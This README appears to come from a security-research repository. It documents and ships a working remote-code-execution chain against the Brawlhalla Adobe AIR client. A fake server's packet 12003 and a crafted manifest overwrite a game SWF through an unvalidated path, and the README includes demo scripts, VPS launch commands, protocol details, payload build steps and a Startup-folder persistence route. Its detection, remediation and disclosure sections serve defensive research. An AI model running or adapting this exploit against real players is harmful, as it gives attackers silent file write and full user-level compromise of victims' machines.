*One unauthenticated packet, any writable path.*

# brawlhalla2shell

This reproduction uses one server-delivered content update to launch Windows
Calculator from the Brawlhalla (Steam app 291550, build 27096396) Adobe AIR
client. The writeup below explains the unvalidated manifest path and the
complete chain from packet 12003 to native process execution.

From 64-bit Python 3 on Windows, run:

```powershell
python host\run_demo.py
```

The script backs up `UI_1.swf`, starts a local user server (TCP 23001) and
content host (HTTP 8080), sends the fixed 12003 update packet, and serves a
4,779-byte SWF through the manifest. The terminal shows the packet exchange, the
target hash flip, and the payload execution on relaunch. Calculator remains open
for inspection when the proof succeeds. Run output and artifacts stay in
`evidence/`.

The PoC uses its own loopback server, so the client trusts the manifest without
a prompt. The same packet works with a remote host on an untrusted network: the
manifest URL is supplied by the server and fetched over plain HTTP.

## Writeup

This is a build-specific proof of code execution in the Brawlhalla (Steam app
291550, buildid 27096396) Adobe AIR 51.0 client. A user server supplies a
content manifest over packet 12003; the client fetches the manifest and writes
attacker-controlled bytes to an attacker-controlled path. Replacing a shipped
SWF yields ActionScript execution inside the AIR application on the next launch,
with the app's `extendedDesktop` privileges.

### The primitive

A Brawlhalla client can be pointed at an arbitrary user server on the command
line:

```text
Brawlhalla.exe -h <host> -p <port>
```

That server does not have to complete a login. Immediately after the client
sends `LOGIN_VERSION` (packet `30`), the server may send **packet `12003`**: a
one-bit "has update" flag followed by a URL. The client `GET`s the URL, parses a
JSON manifest, `GET`s every `files[].url`, and writes the bytes under
`%APPDATA%\BrawlhallaAir\Local Store\AdditionalContent\<files[].name>`.

`name` is passed to `File.resolvePath()` **without validation**. An absolute
path or a `..\..` path escapes the content directory.

The content manager (`§_-E2d§`, *ChecksumManager*) handles `12003` by reading
the boolean and URL and starting a `URLLoader` GET:

```as3
// §_-E2d§.§_-S59§ — 12003 handler
§_-E2d§.§_-H17§ = new §_-oC§(§_-E2d§.§_-h4O§, §_-E2d§.§_-u1N§, null, 5000);
_loc4_ = §_-E2d§.§_-H17§.§_-x1N§(_loc3_);   // URLLoader GET
```

The write is raw:

```as3
// §_-E2d§.§_-E6a§ — write path
_loc4_ = File.applicationStorageDirectory;        // %APPDATA%\BrawlhallaAir\Local Store
_loc4_ = _loc4_.resolvePath("AdditionalContent");  // createDirectory()
_loc4_ = _loc4_.resolvePath(param1);               // param1 = files[].name, UNVALIDATED
_loc7_ = new FileStream();
_loc7_.open(_loc4_, FileMode.WRITE);
_loc7_.writeBytes(param2);
```

There is no basename sanitisation on the download path. The manager does have a
basename helper, but it is used only when hashing an already-loaded resource for
the integrity report — never before the write.

### The chain

```text
victim: Brawlhalla.exe -h attacker -p 23001
   │  TCP 23001  handshake 178 / LOGIN_VERSION 30
   ▼
fake user server ── 12003 {hasUpdate=1, url} ──► client
   │  HTTP GET <url>            (plain http accepted)
   ▼
JSON manifest {gameVersion, replayVersion, files:[{name,url,stage}]}
   │  HTTP GET url  per file
   ▼
§_-E2d§.§_-E6a§:  File.applicationStorageDirectory/AdditionalContent + "/" + name
                  File.resolvePath(name)      ← attacker-controlled
                  FileStream.open(..., WRITE), writeBytes
   ▼
name = "C:\...\Brawlhalla\UI_1.swf"
   ▼
next launch: §_-Q1Q§.§_-D2I§  Loader.loadBytes(bytes, LoaderContext(false, currentDomain))
             allowCodeImport = true → code runs in the app sandbox
```

The whole chain is three packets and two HTTP GETs. The content-update feature
ships enabled, and the manifest URL comes from the server; nothing is signed or
pinned to a host.

### The protocol

Brawlhalla TCP framing (user server), from the client's own socket class:

| field | encoding |
|---|---|
| type | `u16` big-endian; if bit 15 is set, a `u32` sender id follows |
| length | `u16` big-endian, payload bytes |
| payload | bitstream, bits written MSB-first |

Bitstream primitives: `bool` = 1 bit; `string` = 16-bit length, then the bytes,
all bit-shifted (a string after a bool is not byte-aligned).

Login sequence observed:

| time | direction | packet |
|---|---|---|
| connect | client → server | `178` `CLIENT_SERVER_TCP_HANDSHAKE`, string `Brawlhalla client to server protocol 1.0` |
| +0 ms | client → server | `30` `LOGIN_VERSION`, empty payload, sender id `6` |
| +0 ms | server → client | `12000` `LOGIN_CHALLENGE` (not required for the exploit) |
| +0 ms | server → client | **`12003`** `hasUpdate:bool=true`, `url:string` |

`12003` alone is sufficient. In the single-packet run the server sent only one
`12003` (no `12000`, no authentication exchange) and the file was still written.

### The manifest

Parsed by `§_-E2d§.§_-h4O§`:

```json
{
  "gameVersion": 11011,
  "replayVersion": 1,
  "files": [
    {
      "name": "C:\\Program Files (x86)\\Steam\\steamapps\\common\\Brawlhalla\\UI_1.swf",
      "url": "http://127.0.0.1:8080/payload",
      "stage": "Required"
    }
  ]
}
```

- `name` — the write target, used raw. Both absolute paths and `..\` traversal
  were verified.
- `url` — fetched with `URLLoader` in `URLLoaderDataFormat.BINARY`. No scheme
  check, no host allowlist, no TLS requirement (plain `http://` was used).
- `stage` — one of `Required`, `Lib`, `Core`, `Anim`, `Init`, `Game`. It decides
  load order and, for `Required`/`Lib`/`Core`, whether the SWF is merged into
  the app domain.
- `gameVersion` — informational online; the offline path discards content when
  it does not equal `11011`.

Downloads are written to `ContentManifest.bhalla` (XOR-obfuscated, then zlib
compressed) in the normal path and re-applied on later starts, which is how a
legitimate content patch survives a restart. Writing outside
`AdditionalContent` bypasses that bookkeeping entirely.

### Why it executes

The resource loader (`§_-Q1Q§`) loads SWF resources like this:

```as3
// §_-Q1Q§.§_-D2I§
if (§_-I5I§(§_-b6Y§, fileName)) {
    _loc2_ = ApplicationDomain.currentDomain;
} else {
    _loc2_ = new ApplicationDomain(ApplicationDomain.currentDomain);
}
_loc3_ = new LoaderContext(false, _loc2_);
_loc3_.allowCodeImport = §_-Z2w§ == "SWF";
§_-43K§.loadBytes(§_-D1p§, _loc3_);
```

`§_-I5I§` returns true for stage `Lib`/`Core`/`Required` or for a file name
starting with `UI_` — i.e. for most of the UI library, which is exactly what a
legitimate content patch is allowed to replace. The replacement SWF is merged
into `ApplicationDomain.currentDomain` with `allowCodeImport = true`, so it runs
with the AIR application's permissions. The descriptor declares
`supportedProfiles extendedDesktop`, so the payload gets full user-level code
execution: `File`, `NativeProcess`, `File.openWithDefaultApplication`, and so
on.

### Why the server is trusted

The client does compute SHA-256 hashes of content files, but only to fold them
into an integrity report sent to the **server** (packet `177`,
`ClientIntegrityResponse`). There is no signature, no pinned publisher, and no
expected hash from a trusted source. A server that does not care about the
answer gets whatever bytes it asked for.

### Impact

- **Arbitrary file write** with arbitrary bytes, as the logged-in user,
  silently and before authentication.
- **Code execution** inside the AIR application on the next launch, with
  `extendedDesktop` privileges.
- **Persistence**: writing to the Startup folder (or another auto-run location)
  executes at logon without waiting for a game relaunch.
- **Full user-level compromise** of the client machine, not just the game
  session. The proof payload is deliberately harmless (marker file, a `.bat`
  that runs `calc`), but the primitive is general.

This is a client-side RCE, not a gameplay cheat. The attacker runs a fake user
server; the victim machine does the writing and the executing.

### Evidence

All runs used the untouched Steam install and restored it afterwards.

| run | primitive | result |
|---|---|---|
| `run_20261206_215258` | replace `UI_1.swf` | hash flip in **25.2 s**, exec in **8.5 s**, `CalculatorApp.exe` pid 15024 at **8.8 s**, restore ok |
| `remote_20261206_220942` | join a host on another machine (`XXX`) from the main PC | SWF replaced in **24.6 s**, exec **8.0 s**, calc pid 20196 at **8.2 s**, restore ok |
| `single_packet_12003` | write `C:\Users\Public\bh_probe.txt` | 19 B written from one `12003`, no `12000`, no auth |
| live internet test | client on a separate network → VPS host | manifest + payload fetched; `UI_1.swf` became the 4,779-byte payload |

Key values:

| item | value |
|---|---|
| original `UI_1.swf` | 2,330,368 B, sha256 `EE53CB29F49F1CF1EAED5FAFB82A97909679D2D5145D78B110CC915543BB6FE9` |
| payload `evil.swf` | 4,779 B, sha256 `800DFE9027A0BB2624E288004E5172E5F7D31DCB3D352E5BF793C84E8BAB61F0` |
| marker | `C:\Users\Public\bh_swf_marker.txt` — `Evil.main() ran inside BrawlhallaAir` |
| exec log | `C:\Users\Public\bh_swf_exec.txt` — written by the dropped `.bat` |
| calc check | process-level `tasklist` check, not just a log line |

The install was restored after every run and verified by hash; the game was
launched once more afterwards to confirm it still boots.

### Running it

Local loopback is the simplest form. The demo backs up the target, starts the
fake host, launches the client, waits for the hash flip, relaunches, checks the
marker/exec/calc, and restores the SWF in a `finally` block.

```powershell
python host\run_demo.py
```

If the game lives outside the default Steam path:

```powershell
python host\run_demo.py --game "D:\SteamLibrary\steamapps\common\Brawlhalla"
```

For a remote host (VPS), use `vps_serve.py` on the server and join from the
client:

```bash
python3 vps_serve.py --public-ip <VPS_PUBLIC_IP> \
  --target "C:\Program Files (x86)\Steam\steamapps\common\Brawlhalla\UI_1.swf"
```

```powershell
& "C:\Program Files (x86)\Steam\steam.exe" -applaunch 291550 -h <VPS_PUBLIC_IP> -p 23001
```

`--target` is a path on the **joining** machine; the VPS only sends it as a
string.

One environment note: on the tested machine, launching `Brawlhalla.exe` directly
crashes in `SteamAir.dll` (`0xc0000005`) because the Steam AIR extension needs
Steam's launch context. The demo therefore launches through Steam
(`steam.exe -applaunch 291550 ...`) by default; pass `--launch direct` to
override on machines where the direct launch works.

To restore by hand, either copy the `.orig` backup back over `UI_1.swf`, or use
Steam → Brawlhalla → Properties → Installed files → **Verify integrity of game
files**, then delete `C:\Users\Public\bh_swf_*`.

### Limits

- **Network leg.** Loopback for the mechanical tests, plus one real remote run
  and one live internet test. The host is an independent process; the client
  self-reported the join.
- **Command-line join.** The victim must start the game with `-h`/`-p`
  (shortcut, `.bat`, or Steam launch options). A click-driven join through the
  in-game lobby browser was not reproduced; the lobby browser does not accept an
  arbitrary server address.
- **Relaunch needed.** The manifest arrives ~12 s after the client starts, by
  which time `UI_1.swf` is usually already loaded. The swapped file executes on
  the next start. Writing to the Startup folder is an immediate-to-write,
  logon-executed alternative.
- **Write permission.** The Steam install in this lab has
  `BUILTIN\Users: FullControl` (Steam's ACL), so the game directory is writable.
  Under a protected install the SWF-overwrite leg fails; the Startup-folder leg
  still works.
- **No EAC / authenticated session tested.** The exploit happens before
  authentication and before any EAC packet.

### Detection

- `%APPDATA%\BrawlhallaAir\Local Store\AdditionalContent\` or
  `ContentManifest.bhalla` appearing on a machine that never ran a content
  update.
- Game files whose hashes differ from Steam's manifest (`UI_*.swf`,
  `BrawlhallaAir.swf`). Verify integrity restores them.
- Process tree: `Brawlhalla.exe` → `cmd.exe` / `wscript.exe` /
  `powershell.exe`, or a game launch followed by `calc.exe`-style children.
- A `Brawlhalla.exe` command line containing `-h` and `-p`.

### Remediation

Client-side fix:

- Treat `files[].name` as a file name, not a path: take the basename, reject
  absolute paths and `..`, and confine writes to `AdditionalContent`.
- Require HTTPS with a pinned host for manifests, and do not fetch from whatever
  URL the login server names.
- Verify a signature or at least an expected SHA-256 before writing or loading
  anything. Ship the content manifest signed.
- Do not merge server-deliverable SWFs into `ApplicationDomain.currentDomain`
  with `allowCodeImport = true`.

User-side: do not launch Brawlhalla with `-h`/`-p` for servers you do not own,
and check Steam launch options for injected arguments. There is no vendor patch
to wait for on this build — it is the content-update feature working as
designed.

### Disclosure

This is a security-research artifact. Do not publish a working exploit, and do
not use it against third parties. Report the issue privately to the vendor
(Blue Mammoth Games / Ubisoft) and give them time to fix it before any public
write-up.

### Layout

```text
README.md                 this document
BRAWLHALLA_RCE.md         longer original write-up with code excerpts
docs/AUDIT.md             sink audit of the AS3 client
docs/VULN_SCAN.md         binary/PE/component scan
docs/RDP_DEPLOY.md        hosting notes for a remote lab box
docs/VPS_TEST.md          VPS → own-PC test guide

host/
  bh_host.py              fake user server (TCP 23001) + content host (HTTP 8080)
  run_demo.py             local end-to-end demo
  run_remote.py           client side against a host on another machine
  join.bat                client-side launcher (-h/-p)
  payload/evil.swf        compiled harmless PoC payload
  payload/src/            Haxe source + flash extern stubs

vps_serve.py              internet-facing launcher for bh_host.py
rdp_kit/                  deployable host kit (optional)
_re/                      decompiler export + helper scripts
evidence/                 logs, result JSON, hashes, artifacts
```

Rebuild the payload with Haxe 4.3.x:

```bash
haxe -main Evil -swf evil.swf -cp stubs
```

### Provenance

- Client: Steam install at
  `C:\Program Files (x86)\Steam\steamapps\common\Brawlhalla`,
  `appmanifest_291550.acf` buildid `27096396`; `BrawlhallaAir.swf` as hashed
  above; `META-INF\AIR\application.xml` AIR 51.0,
  `supportedProfiles extendedDesktop`.
- Decompiler: JPEXS FFDec 26.6.0, `-export script` over the shipped SWF; the
  classes quoted are verbatim from that export (`_re/classes/`).
- Packet ids recovered from the Haxe static initializer; `§_-3Q§` resolves to
  `12003`.
- Server: `host/bh_host.py`. Demo: `host/run_demo.py`, logs in `evidence/`.
